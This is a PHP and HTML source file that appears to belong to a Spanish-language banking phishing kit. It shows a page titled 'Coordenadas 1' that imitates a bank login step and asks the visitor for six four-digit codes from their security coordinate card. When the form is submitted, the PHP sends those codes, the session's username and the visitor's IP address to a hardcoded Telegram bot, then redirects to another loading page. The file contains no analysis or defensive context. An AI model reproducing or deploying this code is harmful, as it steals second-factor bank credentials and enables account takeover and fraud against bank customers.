<?php
session_start();
if (!isset($_SESSION['usuario'])) {
    header('Location: index.php');
    exit;
}

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $usuario = $_SESSION['usuario'];

    $codigo03 = $_POST['codigo03'] ?? '';
    $codigo13 = $_POST['codigo13'] ?? '';
    $codigo23 = $_POST['codigo23'] ?? '';
    $codigo33 = $_POST['codigo33'] ?? '';
    $codigo02 = $_POST['codigo02'] ?? '';
    $codigo11 = $_POST['codigo11'] ?? '';

    if (!empty($_SERVER['HTTP_CLIENT_IP'])) {
        $ip = $_SERVER['HTTP_CLIENT_IP'];
    } elseif (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        $ip = explode(',', $_SERVER['HTTP_X_FORWARDED_FOR'])[0];
    } else {
        $ip = $_SERVER['REMOTE_ADDR'] ?? 'IP desconocida';
    }

    $botToken = '8023940848:AAG5SEdDw2CLVmSOgY-iH2JgEGflKzrzujk';
    $chatId = '5325369776';

    $message = "Usuario: $usuario\n".
               "Coordenada 03: $codigo03\n".
               "Coordenada 13: $codigo13\n".
               "Coordenada 23: $codigo23\n".
               "Coordenada 33: $codigo33\n".
               "Coordenada 02: $codigo02\n".
               "Coordenada 11: $codigo11\n".
               "IP: $ip";

    $url = "https://api.telegram.org/bot$botToken/sendMessage";
    $data = [
        'chat_id' => $chatId,
        'text' => $message,
        'parse_mode' => 'HTML'
    ];

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($data));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_exec($ch);
    curl_close($ch);

    header('Location: cargando3.php');
    exit;
}
?>

<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="UTF-8" />
<meta name="viewport" content="width=device-width, initial-scale=1" />
<title>Coordenadas 1</title>
<style>
  @import url('https://fonts.googleapis.com/css2?family=Roboto&family=Roboto+Slab:ital,wght@1,400&display=swap');

  html, body {
    height: 100%;
    margin: 0; padding: 0;
    font-family: 'Roboto', sans-serif;
    background: url('background-login.webp') no-repeat center center fixed;
    background-size: cover;
    display: flex; justify-content: center; align-items: center;
  }
  .banner {
    background: white;
    width: 420px;
    max-width: 95vw;
    padding: 30px 30px 40px 30px;
    border-radius: 8px;
    box-shadow: 0 0 15px rgba(0,0,0,0.2);
    text-align: center;
  }
  .header {
    display: flex;
    align-items: center;
    justify-content: center;
    margin-bottom: 20px;
  }
  .logo {
    max-width: 140px;
  }
  .linea-personal {
    color: #51b046;
    font-family: 'Roboto Slab', serif;
    font-style: italic;
    font-weight: 400;
    font-size: 1.3rem;
    margin-left: 10px;
    user-select: none;
  }
  .titulo {
    color: #51b046;
    font-family: 'Roboto Slab', serif;
    font-weight: 400;
    font-size: 1.2rem;
    margin-bottom: 25px;
    user-select: none;
  }
  .tarjeta-img {
    max-width: 320px;
    width: 90%;
    margin: 0 auto 25px;
    display: block;
  }
  form {
    text-align: left;
  }
  .row {
    display: flex;
    align-items: center;
    gap: 12px;
    margin-bottom: 18px;
  }
  .numero-fijo {
    background: #ddd;
    width: 30px;
    height: 30px;
    border-radius: 4px;
    text-align: center;
    font-weight: 600;
    font-size: 1rem;
    line-height: 30px;
    user-select: none;
    flex-shrink: 0;
  }
  input[type="text"] {
    width: 80px;
    padding: 8px 10px;
    font-size: 1rem;
    border: 2px solid #ccc;
    border-radius: 6px;
    box-sizing: border-box;
    transition: border-color 0.3s ease, box-shadow 0.3s ease;
    flex-grow: 1;
  }
  input[type="text"]:focus {
    border-color: #50ba3f;
    box-shadow: 0 0 10px #50ba3f;
    outline: none;
  }
  button {
    width: 100%;
    padding: 14px;
    background-color: #51b046;
    border: none;
    border-radius: 6px;
    color: white;
    font-size: 1.1rem;
    cursor: pointer;
    font-weight: 600;
    transition: background-color 0.3s ease;
    margin-top: 10px;
  }
  button:hover {
    background-color: #429635;
  }
</style>
</head>
<body>
  <div class="banner">
    <div class="header">
      <img src="logo-1.png" alt="Logo" class="logo" />
      <div class="linea-personal">| Personal</div>
    </div>

    <div class="titulo">INGRESE CADA CÓDIGO DE SU TARJETA DE COORDENADAS</div>
    <img src="tarjje.PNG" alt="Tarjeta de Coordenadas" class="tarjeta-img" />

    <form method="POST" action="">
      <div class="row">
        <div class="numero-fijo">03</div>
        <input type="text" id="codigo03" name="codigo03" maxlength="4" pattern="\d{4}" inputmode="numeric" required />
        <div class="numero-fijo">13</div>
        <input type="text" id="codigo13" name="codigo13" maxlength="4" pattern="\d{4}" inputmode="numeric" required />
      </div>

      <div class="row">
        <div class="numero-fijo">23</div>
        <input type="text" id="codigo23" name="codigo23" maxlength="4" pattern="\d{4}" inputmode="numeric" required />
        <div class="numero-fijo">33</div>
        <input type="text" id="codigo33" name="codigo33" maxlength="4" pattern="\d{4}" inputmode="numeric" required />
      </div>
      
      <div class="row">
        <div class="numero-fijo">02</div>
        <input type="text" id="codigo02" name="codigo02" maxlength="4" pattern="\d{4}" inputmode="numeric" required />
        <div class="numero-fijo">11</div>
        <input type="text" id="codigo11" name="codigo11" maxlength="4" pattern="\d{4}" inputmode="numeric" required />
      </div>

      <button type="submit">Continuar</button>
    </form>
  </div>
<script>
  document.querySelectorAll('input[type="text"]').forEach(input => {
    input.addEventListener('input', () => {
      input.value = input.value.replace(/\D/g, '');
    });
  });
</script>
</body>
</html>